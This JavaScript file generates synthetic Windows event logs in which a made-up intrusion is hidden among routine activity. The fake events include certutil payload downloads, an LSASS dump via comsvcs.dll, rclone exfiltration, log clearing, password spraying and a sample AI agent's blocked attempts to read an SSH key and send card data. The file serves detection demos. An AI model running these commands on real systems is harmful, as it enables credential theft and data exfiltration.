// A made-up intrusion hidden in ordinary activity, dated to end yesterday. Names are invented and addresses are reserved for documentation.
export function demo(today = Date.now()) {
  let seed = 41; const rnd = n => (seed = seed * 48271 % 2147483647) % n;
  const end = Math.floor(today / 86400000) * 86400000, at = (daysAgo, h, m) => new Date(end - daysAgo * 86400000 + h * 3600000 + m * 60000).toISOString();
  const S = "C:\\Windows\\System32\\", ev = [];
  const p = (t, host, user, img, cl, parent) => ev.push({ UtcTime: t, Channel: "Microsoft-Windows-Sysmon/Operational", EventID: 1, Computer: host, User: user, Image: img, CommandLine: cl, ParentImage: parent || "C:\\Windows\\explorer.exe" });
  const noise = [["svchost.exe", "svchost.exe -k netsvcs"], ["notepad.exe", "notepad.exe notes.txt"], ["ipconfig.exe", "ipconfig /flushdns"], ["schtasks.exe", "schtasks /query"], ["WindowsPowerShell\\v1.0\\powershell.exe", "powershell -File inventory.ps1"], ["net.exe", "net use"], ["certutil.exe", "certutil -hashfile setup.exe SHA256"], ["taskhostw.exe", "taskhostw.exe"]];
  const when = e => e.time ? e.time * 1000 : Date.parse(e.UtcTime || e.TimeCreated);
  for (let i = 0; i < 640; i++) { const [a, b] = noise[rnd(12) < 11 ? rnd(2) * 7 : rnd(noise.length)]; p(at(rnd(24) + 1, rnd(24), rnd(60)), ["WEB01", "FILE02", "HR-LT14", "FIN-LT03", "DC01"][rnd(5)], "CORP\\" + ["amira", "jon", "svc_backup", "lee"][rnd(4)], S + a, b); }
  for (let i = 0; i < 260; i++) ev.push({ TimeCreated: at(rnd(24) + 1, rnd(24), rnd(60)), Channel: "Security", EventID: [4624, 4634, 4769][rnd(3)], LogonType: 3, Computer: "DC01", TargetUserName: ["amira", "jon", "lee"][rnd(3)], TicketEncryptionType: "0x12", ServiceName: "FILE02$" });
  const iis = S + "inetsrv\\w3wp.exe", web = "IIS APPPOOL\\portal";
  p(at(19, 2, 11), "WEB01", web, S + "cmd.exe", 'cmd.exe /c "whoami"', iis);
  p(at(19, 2, 11), "WEB01", web, S + "whoami.exe", "whoami", S + "cmd.exe");
  p(at(19, 2, 14), "WEB01", web, S + "certutil.exe", "certutil -urlcache -split -f http://192.0.2.44/u.exe C:\\ProgramData\\u.exe", S + "cmd.exe");
  p(at(19, 2, 20), "WEB01", web, S + "schtasks.exe", "schtasks /create /sc hourly /tn Updater /tr C:\\ProgramData\\u.exe", S + "cmd.exe");
  p(at(17, 23, 40), "WEB01", "CORP\\svc_backup", S + "net.exe", 'net group "Domain Admins" /domain', S + "cmd.exe");
  p(at(17, 23, 42), "WEB01", "CORP\\svc_backup", S + "nltest.exe", "nltest /domain_trusts", S + "cmd.exe");
  p(at(16, 1, 5), "WEB01", "CORP\\svc_backup", S + "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\ProgramData\\l.dmp full", S + "cmd.exe");
  ev.push({ TimeCreated: at(15, 1, 30), Channel: "Security", EventID: 4624, LogonType: 10, Computer: "FILE02", TargetUserName: "svc_backup", IpAddress: "192.0.2.61" });
  ev.push({ TimeCreated: at(12, 3, 2), Channel: "Security", EventID: 4662, Computer: "DC01", SubjectUserName: "svc_backup", Properties: "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}" });
  ev.push({ TimeCreated: at(12, 3, 30), Channel: "Security", EventID: 4728, Computer: "DC01", SubjectUserName: "svc_backup", TargetUserName: "Domain Admins" });
  p(at(6, 22, 10), "FILE02", "CORP\\svc_backup", "C:\\ProgramData\\7z.exe", "7z.exe a -pw1nter fin.7z D:\\Finance", S + "cmd.exe");
  p(at(6, 23, 5), "FILE02", "CORP\\svc_backup", "C:\\ProgramData\\rclone.exe", "rclone.exe copy C:\\ProgramData\\fin.7z store:in --config r.conf", S + "cmd.exe");
  p(at(5, 0, 2), "FILE02", "CORP\\svc_backup", S + "wevtutil.exe", "wevtutil cl Application", S + "cmd.exe");
  // Two real indicators from public Cisco Talos reporting on MuddyWater (March 2026), so the demo shows what a match looks like.
  ev.push({ UtcTime: at(19, 2, 16), Channel: "Microsoft-Windows-Sysmon/Operational", EventID: 1, Computer: "WEB01", User: web, Image: "C:\\ProgramData\\u.exe", CommandLine: "u.exe", ParentImage: S + "cmd.exe", Hashes: "SHA256=15061036C702AD92B56B35E42CF5DC334597E7311E98D2FDD3815A69AC3B1D84" });
  ev.push({ UtcTime: at(19, 2, 17), Channel: "Microsoft-Windows-Sysmon/Operational", EventID: 22, Computer: "WEB01", User: web, Image: "C:\\ProgramData\\u.exe", QueryName: "uppdatefile.com" });
  // An AI agent that offmap is watching, in the format of its alerts.jsonl.
  const agent = (t, action, target, why) => ev.push({ alert: "blocked", action, target, why, program: "/opt/agent/run", pid: 4127, time: Date.parse(t) / 1000 });
  agent(at(8, 14, 2), "read", "/home/amira/.ssh/id_ed25519", "not a permitted action");
  agent(at(8, 14, 3), "start", "/usr/bin/curl", "not a permitted action");
  agent(at(8, 14, 4), "send", "paste.example.net", "contains a card number");
  for (let i = 0; i < 14; i++) ev.push({ TimeCreated: new Date(Date.parse(at(18, 4, 0)) + i * 20000).toISOString(), Channel: "Security", EventID: 4625, LogonType: 3, Computer: "DC01", TargetUserName: ["amira", "jon", "lee", "svc_backup", "admin", "backup", "test", "sql", "it", "hr", "fin", "ops", "web", "print"][i], IpAddress: "192.0.2.44" });
  ev.push({ TimeCreated: at(18, 4, 6), Channel: "Security", EventID: 4624, LogonType: 3, Computer: "DC01", TargetUserName: "svc_backup", IpAddress: "192.0.2.44" });
  for (let i = 0; i < 40; i++) ev.push({ UtcTime: new Date(Date.parse(at(19, 3, 0)) + i * 300000 + rnd(9000)).toISOString(), Channel: "Microsoft-Windows-Sysmon/Operational", EventID: 3, Computer: "WEB01", User: web, Image: "C:\\ProgramData\\u.exe", DestinationIp: "203.0.113.70", DestinationPort: 443 });
  p(at(17, 23, 46), "WEB01", "CORP\\svc_backup", S + "net.exe", "net use \\\\FILE02\\Finance MadeUp-Pass-1 /user:CORP\\svc_backup", S + "cmd.exe");
  return ev.sort((a, b) => when(a) - when(b)).map(e => JSON.stringify(e)).join("\n");
}
